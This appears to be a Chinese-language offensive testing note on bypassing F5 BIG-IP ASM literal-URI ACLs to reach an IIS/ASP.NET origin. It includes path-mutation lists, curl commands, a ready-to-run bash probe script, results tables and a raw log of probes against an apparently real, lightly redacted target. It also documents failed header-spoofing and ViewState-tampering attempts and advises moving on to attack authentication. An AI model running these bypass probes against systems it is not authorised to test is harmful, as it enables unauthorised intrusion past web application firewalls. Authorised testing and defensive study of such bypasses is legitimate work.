# F5 BIG-IP ASM「字面 URI 签名」ACL 的路径变体绕过（IIS/ASP.NET 侧）—— 判据矩阵与边界

> 一句话：`;/`、`%20/` 等变体能绕过 F5 按「字面 URI」写的 ACL 直达 IIS/ASP.NET 源站；
> 但如果源站不把这些变体归一化回真实文件，结果只是拿到源站指纹（黄页/customErrors/Dynatrace），
> **不构成受保护资源重新暴露**。同一条绕过也绕不过「模式规则」和「请求体签名规则」。

## 0. 适用前提（三个条件同时满足才值得测）

1. 目标前置 F5 BIG-IP ASM，被拦请求返回**固定长度 HTML 拦截页**：
   本例 `HTTP 200 / 9819B / <title>Solicitud Rechazada</title>`，
   响应头只有 `Cache-Control / Connection / Content-Type: text/html; charset=utf-8 / Pragma / Content-Length`，
   **完全没有源站头**。
2. 源站是 IIS + ASP.NET，且 `customErrors=Off`：只要真打到源站就会泄
   `[HttpException]: The file '...' does not exist.` 黄页，
   并带 `X-OneAgent-JS-Injection: true`、`Set-Cookie: dtCookie=…`、`Set-Cookie: TS0xxxxxxx=…`（Dynatrace OneAgent + F5 会话 cookie）。
3. 站点上存在若干「正常访问也 404 黄页」的路径，可作为「源站长什么样」的对照样本。

判据的核心就是**拦截页 vs 源站页**的二元对照，不看状态码单一指标。

## 1. 必带开关（否则全是假阴性）

```bash
curl -sS -k --noproxy '*' --path-as-is --max-time 20 \
     -H "User-Agent: $UA" "https://$HOST$PATH"
```

| 开关 | 作用 | 不加会怎样 |
|---|---|---|
| `--path-as-is` | 保留原始 `;/`、`%20/`、`..` 形态 | curl 本地先归一化成 `/`，请求又回到被拦路径，永远测不出 |
| `--noproxy '*'` | 绕过本机 fake-ip / 企业代理 | 拿到代理页，造出假 200/假 404，判据全废 |
| 间隔 ≥2s、单线程 | ASM 会按频率加严 | 连发后基线也开始返回非 9819，判据混乱 |

## 2. 基线（先确认「确实是被 ASM 拦」而不是端点不存在）

```bash
curl -sk --noproxy '*' --path-as-is -o base.body -D base.hdr \
  -w '%{http_code} %{size_download}\n' "https://$HOST/mdu/default.aspx"
# 期望：200 9819
# 头：仅 Cache-Control/Connection/Content-Type/Pragma/Content-Length
# 体：<title>Solicitud Rechazada</title>（无任何 ASP.NET 痕迹）
```

同时打 `/mdu/` 应得到**同样长度同样正文**的拦截页（说明是按前缀/字面路径整体拦的）。

## 3. 变体矩阵（实测结果，数值可供对照）

| 变体路径 | 结果 | 源站头 | 正文族 |
|---|---|---|---|
| `/mdu/default.aspx`（基线） | 200 / 9819 | 无 | ASM「Solicitud Rechazada」 |
| `/mdu/;/default.aspx` | **404 / 3959** | dtCookie + TS01352d7a + X-OneAgent | ASP.NET「The resource cannot be found.」+ `[HttpException]: The file '/mdu/;/default.aspx' does not exist.` |
| `/mdu/;/default.aspx`（重复一次） | 404 / 3958 | 有 | 同型，归一化正文 hash 一致（5bc67019…）⇒ 可重复 |
| `/mdu/%20/default.aspx` | **404 / 3126** | 有 | ASP.NET 404 黄页 |
| `/mdu/%252e/default.aspx` | 404 / 1677–1679 | 有 | IIS 静态「404 - File or directory not found.」 |
| `/mdu/default.aspx.`（尾随点） | 同上 | 有 | IIS 静态 404 |
| `/mdu/default.aspx%20`（尾随空格） | 同上 | 有 | IIS 静态 404 |
| `/mdu/;/` | 404 / 1677–1679 | 有 | IIS 静态 404 |

**可复用的变异体清单**：`;/`、`/;/`、`%20/`、`%252e`、尾随 `.`、尾随 `%20`、`%3b/`、`%2f` 双编码。

## 4. 判定：什么算「穿透到源站」

三条同时成立：

1. **长度换族**：从固定的 9819B 换到 3xxx / 1xxx；
2. **源站专有响应头出现**：`X-OneAgent-JS-Injection`、`X-ruxit-JS-Agent`、`Set-Cookie: dtCookie=…`、`Set-Cookie: TS0…`；
3. **正文是 ASP.NET 黄页**：`The resource cannot be found.` 或 `[HttpException]: The file '...' does not exist.`（IIS 静态 404 只算「到了 IIS」，不算到 ASP.NET 应用层）。

可重复性：同一变体 ≥2 次，归一化正文 hash 一致。

## 5. 关键边界：穿透 ≠ 拿到资源（本条的真正结论）

本例 `;/` 变体回显里**字面保留了 `;/`**：
`[HttpException]: The file '/mdu/;/default.aspx' does not exist.`

即：F5 漏判 → 请求到达 IIS/ASP.NET；但 IIS 也**没有**把 `;/` 当成路径分隔符归一化成 `default.aspx`，
所以拿不到真实文件，只拿到黄页（源站指纹：customErrors=Off、IIS 版本、Dynatrace）。

**判读口诀**：看 HttpException 里的路径是否字面保留了变异体。
- 保留了 ⇒ 只是边缘漏判，资源没打开；
- 被归一化成真实文件名却仍返回内容 ⇒ 才是真正的「受保护资源重新暴露」。

## 6. 同一条绕过救不了的方向（逐条实测阴性，直接抄）

| 尝试 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 诊断面 | `GET /mdu/;/Trace.axd` | 200 / 9819 | 该规则是**模式匹配**，`;/` 绕过无效 |
| 配置文件 | `GET /mdu/;/web.config` | 404 / 1678（IIS 静态 404） | IIS 自身拒绝，与 ASM 无关 |
| 请求体签名 | `POST /mdu/login/login.aspx` 原样 `__VIEWSTATE` | 200 / 9819 | ASM 对 body 做签名拦截 |
| 同上 | 单字节翻转 `__VIEWSTATE`（urlencoded） | 200 / 9819 | 从未出现 `Validation of viewstate MAC failed` |
| 同上 | 同一篡改体 `multipart/form-data` | 200 / 9819 | 换 Content-Type 也绕不开 |
| 方法短路 | `HEAD` / `OPTIONS /mdu/default.aspx` | 200 / 9819 | 无效 |
| 头短路 | `X-Original-URL: /mdu/login/login.aspx` | 200 / 9819 | 无效 |
| 头短路 | `X-Rewrite-URL: …` | 200 / 9819 | 无效 |
| 头短路 | `Authorization: Bearer zzq-bypass-probe` | 200 / 9819 | 无效 |
| 头短路 | `X-Forwarded-For: 127.0.0.1` | 200 / 9819 | 无效 |
| 头短路 | `Range: bytes=0-200` | 200 / 9819 | 无效 |
| 头短路 | `Accept-Encoding: gzip,deflate` | 200 / 9819 | 无效 |
| 已放行资源对照 | `GET /mdu/;/Telerik.Web.UI.WebResource.axd?type=rau` | 200 / 0B | 与字面路径行为一致，**不是**新暴露 |

**结论**：这条手法覆盖的只有「路径字面规则」。遇到「模式规则 / 请求体签名 / 方法维度规则」一律无效。
若边界测试全阴性，就别在路径变体上继续耗时间，转去打应用层接口与认证面。

## 7. 探测脚本

```bash
#!/bin/bash
# f5_literal_path_bypass_probe.sh
# 用途：判断 F5 BIG-IP ASM 是否只按「字面 URI」做 ACL，以及穿透后是否真能取到资源
set -u
HOST="${HOST:?usage: HOST=target.example.com BASE=/mdu FILE=default.aspx bash $0}"
BASE="${BASE:-/mdu}"          # 被 ASM 按字面路径拦截的虚拟目录
FILE="${FILE:-default.aspx}"  # 目录下的已知页面
UA="${UA:-Mozilla/5.0 (compatible; probe)}"
OUT="${OUT:-./f5probe}"; mkdir -p "$OUT"

C=(curl -sS -k --noproxy '*' --path-as-is --max-time 20 -H "User-Agent: $UA")

probe(){  # probe <tag> <path>
  local tag="$1" path="$2" hdr="$OUT/$tag.hdr" bod="$OUT/$tag.body"
  local meta; meta=$("${C[@]}" -o "$bod" -D "$hdr" -w '%{http_code} %{size_download}' \
                     "https://$HOST$path" 2>"$OUT/$tag.err" || echo "000 0")
  local src="no-src" fam="?"
  grep -qiE 'X-OneAgent-JS-Injection|dtCookie=|^Set-Cookie: TS[0-9A-Za-z]+=' "$hdr" && src="ORIGIN"
  grep -qi 'Solicitud Rechazada'                 "$bod" && fam="ASM-BLOCK"
  grep -qi 'The resource cannot be found'        "$bod" && fam="ASPX-404"
  grep -qi '\[HttpException\]'                   "$bod" && fam="ASPX-EXC"
  grep -qi '404 - File or directory not found'   "$bod" && fam="IIS-404"
  printf '%-14s %-32s %-12s %-8s %s\n' "$tag" "$path" "$meta" "$src" "$fam"
  sleep 2
}

echo "tag            path                             code/bytes   src      body"
probe base       "$BASE/$FILE"            # 期望 ASM-BLOCK / 9819 / no-src
probe semi       "$BASE/;/$FILE"          # 期望 ASPX-404 或 ASPX-EXC / 带 ORIGIN 头
probe semi_rep   "$BASE/;/$FILE"          # 重复一次验证可重复
probe pct20      "$BASE/%20/$FILE"
probe pct252e    "$BASE/%252e/$FILE"
probe tail_dot   "$BASE/$FILE."
probe tail_sp    "$BASE/$FILE%20"
probe semi_root  "$BASE/;/"

echo
echo "== 边界对照（全 9819/ASM-BLOCK 说明该绕过只覆盖路径字面规则）=="
probe trace      "$BASE/;/Trace.axd"
probe webconfig  "$BASE/;/web.config"
```

`ASPX-EXC` 正文里请确认 HttpException 中的路径：
- 字面保留 `;/` / `%20` ⇒ **只穿透，未归一化，资源未打开**；
- 已变成真实文件名 ⇒ 才是资源级暴露。

## 8. 常见失败原因

1. 忘 `--path-as-is` → curl 本地归一化，得到假阴性；
2. 走本机代理/fake-ip → 拿到代理页，假 200；
3. 只看状态码：把「404 但带 dtCookie/TS*」误判成绕过失败；
4. 反向误判：一看到源站头就宣布「文件已可读」，实际正文是 HttpException 说文件不存在；
5. 目标 ASM 策略本就是正则/模式匹配（如 `Trace.axd`、`web.config`、登录 POST），字面变异体不适用；
6. 频率过高被 ASM 加严，基线也开始非 9819，导致整张矩阵失真。

## 9. 实测原始快照（脱敏）

```
[base]  GET  /mdu/default.aspx            -> 200 9819B  Solicitud Rechazada   （无源站头）
[b1]    GET  /mdu/;/default.aspx          -> 404 3959B  ASPX 黄页 + HttpException('/mdu/;/default.aspx')
                                                     Set-Cookie: dtCookie=… / TS01352d7a=…
[b2]    GET  /mdu/;/default.aspx  (repeat) -> 404 3958B  同 hash 5bc67019…
[c1]    GET  /mdu/%20/default.aspx        -> 404 3126B  ASPX 黄页 + 源站头
[c2]    GET  /mdu/%252e/default.aspx      -> 404 1678B  IIS 静态 404 + 源站头
[c3]    GET  /mdu/default.aspx.           -> 404 1677B  IIS 静态 404 + 源站头
[c4]    GET  /mdu/default.aspx%20         -> 404 1679B  IIS 静态 404 + 源站头
[d1]    GET  /mdu/;/Trace.axd             -> 200 9819B  仍被 ASM 拦（模式规则）
[d2]    GET  /mdu/;/web.config            -> 404 1678B  IIS 自身拒绝
[e1]    POST /mdu/login/login.aspx  原样 ViewState      -> 200 9819B
[e2]    POST /mdu/login/login.aspx  翻转 1 字节 ViewState -> 200 9819B
[e3]    POST /mdu/login/login.aspx  同体 multipart       -> 200 9819B
[f*]    HEAD/OPTIONS/X-Original-URL/X-Rewrite-URL/Bearer/XFF/Range/Accept-Encoding -> 全 200 9819B
```